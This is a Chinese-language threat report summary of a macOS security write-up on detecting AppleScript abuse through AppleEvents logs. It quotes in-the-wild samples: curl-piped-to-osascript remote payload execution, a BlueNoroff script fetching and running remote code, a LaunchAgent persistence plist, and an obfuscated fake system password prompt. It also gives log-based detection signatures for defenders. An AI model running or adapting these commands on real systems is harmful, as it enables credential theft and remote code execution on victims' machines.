# [事件] AEMonitor监控macOS底层AppleEvents精准捕获管道免落地osascript假系统密码框与静音剪贴板窃密案

* **攻击类型**：macOS `osascript` / AppleScript 非内联免落地管道执行、编译态 `.scpt` 混淆逃逸、假系统密码弹窗凭证钓鱼及静音剪贴板窃密
* **活跃时间与地区**：2025—2026 年（报告发布于 2026 年 2 月 21 日，文中提及 Objective-See《The Mac Malware of 2025》及 Apple 近期 XProtect 规则更新；测试日志时间戳为 `2026-02-20`）· 全球 macOS 终端。原文披露的关键机制与覆盖度指标：通过采集 macOS 统一日志（Unified Logs）`com.apple.appleevents` 子系统，在**默认配置（不开启 private data）**下即可稳定捕获假密码弹窗（`syso,dlog`）、音量静音（`aevt,stvl`）、剪贴板读取（`Jons,gClp`）、`/tmp/` 写文件与 `run script`（`syso,dsct`，前 16 个字符）；**开启 private data 后**可进一步覆盖 `tell application` 跨应用指令（如 Terminal 隐藏窗口与执行命令、添加登录项、复制 Safari Cookie）及 `cloneForCompatability` 中前约 1000 字符脚本预览，仅直接调用 Objective-C 框架的动作不产生 AppleEvents。
* **涉事软件与样本**：
  * 披露的在野 macOS 恶意软件与威胁组织：`MacSync`、`Digit Stealer`（`DigitStealer`）、`Phexia`、朝鲜威胁组织 `BlueNoroff`、`Odyssey Stealer`、`XCSSET`、`OSAMiner`、以及 `Mythic apfell` 植入体（使用 `terminals_send`）。
  * 涉事命令行与投递/持久化特征：
    * `MacSync` 管道样本：`curl -k -s ... "http://.../dynamic?txd=$token" | osascript`
    * 常见管道免落地指令：`nohup curl -fsSL hxxps://67e5143a9ca7d2240c137ef80f2641d6.pages[.]dev/1e5234329ce17cfcee094aa77cb6c801.aspx | osascript -l JavaScript > /dev/null 2>&1 &`
    * `BlueNoroff` `.scpt` 动态载荷拉取域名：`hxxps://support.us05web-zoom[.]biz/842799/check`（伪装 Zoom 更新）
    * `Phexia` LaunchAgent 持久化配置：`Label` 为 `com.test.simple`，`ProgramArguments` 为 `/usr/bin/osascript` 与 `/Users/user/Library/gfskjsnghdjsvuxj`，`RunAtLoad` 为 `true`。
  * 关联检测签名与工具：`AEMonitor`（支持 `stream` / `parse` 模式及 Python 模块 `enrich_unified_log`）、Apple XProtect 规则 `MACOS.OSASCRIPT.DUENHA`（UUID：`BD3F3491-8A81-43C4-84F7-23CB3DFC4931`）与 `MACOS.OSASCRIPT.DUAP`（UUID：`6EF56AD6-B1B7-4C7A-AB07-6AFA01303173`）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：非内联脚本投递与命令行脱敏逃逸

* **行为序列与强迫交互**：
  1. 传统 EDR 对 macOS AppleScript 滥用的检测规则高度依赖进程命令行中的明文关键词（如 `osascript -e ... display dialog ... with hidden answer` 且含 `password`、`set volume with output muted`、`clipboard`、`login item` 或 `tell application "Terminal" to set visible of the front window to false`）。
  2. 为规避命令行审计，现代 macOS 恶意软件（`Digit Stealer`、`Phexia`、`BlueNoroff`、`MacSync` 等）改用四种非内联隐藏执行方式：
     * **标准输入管道直传**：通过 `curl ... | osascript` 或 `curl -fsSL ... | osascript -l JavaScript` 将远程脚本直接经 STDIN 送入解释器，进程命令行中完全不出现恶意脚本内容。
     * **落地文件与编译态 `.scpt` 执行**：`Phexia` 通过 LaunchAgent 指向磁盘脚本文件 `/Users/user/Library/gfskjsnghdjsvuxj` 执行；`BlueNoroff`、部分 `MacSync` 变种以及早期的 `XCSSET`、`OSAMiner` 则分发编译态 `.scpt` 文件，诱使通过 Script Editor 或 `osascript` 运行（配合虚假更新伪装，如 Huntress 披露的 Fake Update 场景）。
     * **动态拉取与内存求值（`run script`）**：`BlueNoroff` 的 `.scpt` 文件中仅硬编码目标 URL（如 `hxxps://support.us05web-zoom[.]biz/842799/check`），运行时经 `do shell script "curl -L -k ..."` 拉取载荷再交给 `run script` 求值。
     * **字符串反转与字符码混淆**：部分样本在 `-e` 参数中先对载荷字符串做反转（`reverse of payload's items as text` 再 `run script`），或类似 `Odyssey Stealer` 通过 `run script "run script ... on f3368611526666962209(...)"` 多层嵌套，以及用 `(ASCII character 117) & (ASCII character 110) ...` 拼接 Shell 命令绕过静态字符串匹配。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段终端话术。

#### 阶段 2：系统音量静音与隐藏环境伪装

* **行为序列与强迫交互**：
  1. 恶意脚本进入执行阶段后，首先执行系统音量静音操作（`set volume with output muted`）或隐藏 Terminal 前台窗口（`tell application "Terminal" to set visible of the front window to false`），防止交互提示音或终端窗口引起受害者警觉。
  2. 在底层 `com.apple.appleevents` 统一日志中，静音指令必然产生目标为 `osascript` 自身的 AppleEvent：`{aevt,stvl target='psn '[osascript] {mute=true(0/$)}}`（即便在未开启 private data 的默认日志环境下也可直接捕获）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：原生假系统密码弹窗诱导输入开机密码

* **行为序列与强迫交互**：
  1. 脚本随后调用 `display dialog` 并附带 `default answer "" with hidden answer` 参数弹出隐藏回显的系统级密码输入框；如报告列举的字符串反转混淆示例所示，攻击者常指定 macOS 系统安全框架图标 `System:Library:Frameworks:SecurityInterface.framework:Versions:A:Resources:Lock_LockedState@2x.png` 并将标题伪装为常见开发者工具 `"brew"`，诱骗用户在毫无防备的情况下输入本机登录密码。
  2. 无论外层是否采用 `curl | osascript`、编译态 `.scpt` 还是字符串反转混淆，AppleScript 运行时在渲染该弹窗时均会在 `com.apple.appleevents` 总线向自身发送结构化事件 `syso,dlog`，携带特征字段 `dtxt=utxt(0/$)`（默认空输入）、`htxt=true(0/$)`（隐藏密码回显）与 `givu=150`（或直传提示文本 `utxt(<len>/$<UTF-16 hex>)`）。
* **真实诱骗原话 / 界面文案**：

> **【假冒系统锁图标与 `brew` 标题的伪造登录密码弹窗（还原自文中字符串反转混淆示例）】**
> * 弹窗标题：`"brew"`
> * 弹窗提示：`"Enter login password:"`（“请输入登录密码：”）
> * 视觉伪装特征：引用系统安全接口框架锁图标 `System:Library:Frameworks:SecurityInterface.framework:Versions:A:Resources:Lock_LockedState@2x.png` 并开启 `hidden answer` 掩码输入。

#### 阶段 4：捕获用户密码回执、读取剪贴板与敏感数据窃取

* **行为序列与强迫交互**：
  1. 当受害者在假密码框中点击按钮并提交密码后，系统向 `osascript` 返回一条与前序 `syso,dlog` 共享同一 `returnID`（如 `returnID=22427`）的 `aevtansr` 事件，直接承载用户点击的按钮名称及输入的明文内容。
  2. 同时，恶意脚本可通过 AppleScript 持续读取剪贴板内容（底层在 `com.apple.appleevents` 产生 `Jons,gClp` 事件，默认日志无需开启 private data 即可捕获）、向 `/tmp/.` 隐藏路径写入或加载辅助脚本（触发 `syso,dsct` 携带 `2f0074006d0070002f002e00`），或在获得跨应用控制权后驱使 Finder 复制 Safari Cookie 等敏感数据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **关键非内联投递与混淆样本代码（源自报告原文）**：
  * **1. 管道免落地 `osascript` 执行（`MacSync` 等家族）**：
    ```bash
    nohup curl -fsSL hxxps://67e5143a9ca7d2240c137ef80f2641d6.pages[.]dev/1e5234329ce17cfcee094aa77cb6c801.aspx | osascript -l JavaScript > /dev/null 2>&1 &
    ```
  * **2. `BlueNoroff` 编译态 `.scpt` 动态拉取逻辑**：
    ```applescript
    set fix_url to "hxxps://support.us05web-zoom[.]biz/842799/check"
    set sc to do shell script "curl -L -k \"" & fix_url & "\""
    run script sc
    ```
  * **3. `Phexia` LaunchAgent 持久化配置（`.plist`）**：
    ```xml
    <plist version="1.0">
    <dict>
        <key>Label</key><string>com.test.simple</string>
        <key>ProgramArguments</key>
        <array>
            <string>/usr/bin/osascript</string>
            <string>/Users/user/Library/gfskjsnghdjsvuxj</string>
        </array>
        <key>RunAtLoad</key><true/>
    </dict>
    </plist>
    ```
  * **4. 字符串反转与 `Odyssey Stealer` 多层 `run script` 混淆**：
    ```bash
    osascript -e 'set payload to "\"werb\" eltit htiw rewsna neddih htiw \"\" rewsna tluafed \"gnp.x2@etatS dekcoL_kcoL:secruoseR:A:snoisreV:krowemarf.ecafretnIytiruceS:skrowemarF:yrarbiL:metsyS\" elif noci htiw \":drowssap nigol retnE\" golaid yalpsid"' -e 'set payload to reverse of payload'\''s items as text' -e 'run script payload'
    ```
    ```bash
    osascript -e 'run script "run script \"\" & return & \"on f3368611526666962209(p6418423763347269161)\" & return & ...'
    ```
* **AppleEvents 底层日志指纹与 XProtect 规则映射**：
  * **日志采集命令**：
    ```bash
    log stream --predicate 'subsystem=="com.apple.appleevents" AND (eventMessage contains "event={" OR eventMessage contains "reply={")' --debug
    ```
    （启用 private data 后可追加 `OR eventMessage contains "cloneForCompatability(s=\""` 获取前约 1000 字符脚本文本；持久化采集使用 `sudo log config --subsystem com.apple.appleevents --mode level:debug,persist:debug`。）
  * **核心 `eventMessage` 协议指纹表**：
    | 攻击技术 | `com.apple.appleevents` 日志特征串 | `StandardAdditions.sdef` 语义说明 |
    | :--- | :--- | :--- |
    | **假系统密码弹窗** | `syso,dlog`、`givu=150`、`dtxt=utxt(0/$)`、`htxt=true(0/$)` | 对应 `display dialog`（`dtxt` 为 `default answer`，`htxt` 为 `hidden answer`），通过相同 `returnID` 关联 `aevtansr` 获取用户输入 |
    | **静音系统输出** | `aevt,stvl*mute=true(0/$)` | 对应 `set volume with output muted` |
    | **读取剪贴板数据** | `Jons,gClp` | `osascript` 访问系统剪贴板 |
    | **`ASCII Character` 混淆** | `syso,ntoc` 高频重复后接 `syso,exec` 或 `syso,dsct` | 对应 `ASCII character X` 拼接指令后调用 `do shell script` / `run script`（对应 XProtect `MACOS.OSASCRIPT.DUENHA`） |
    | **执行 `/tmp/.` 隐藏脚本** | `syso,dsct` 含 `2f0074006d0070002f002e00` | UTF-16 十六进制对应 `/tmp/.` 路径下的 `run script`（对应 XProtect `MACOS.OSASCRIPT.DUAP`） |
  * **检测局限性边界**：`event={...}` 内的 `utxt` 字符串在调试日志中被截断为 32 字节（去除空字节后最多约 16 个可读字符）；跨应用指令（`tell application X`）默认被屏蔽为 `<private>`，需显式开启统一日志 private data 方可完整观测；若恶意脚本在 `osascript` 中直接调用 Objective-C 框架 API，则不会触发 AppleEvents。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [AEMonitor: Monitoring macOS Apple Events (syso,dlog & htxt=true) to Detect Non-Inline osascript Fake Password Prompts - Pepe Berba](https://pberba.github.io/security/2026/02/21/aemonitor)
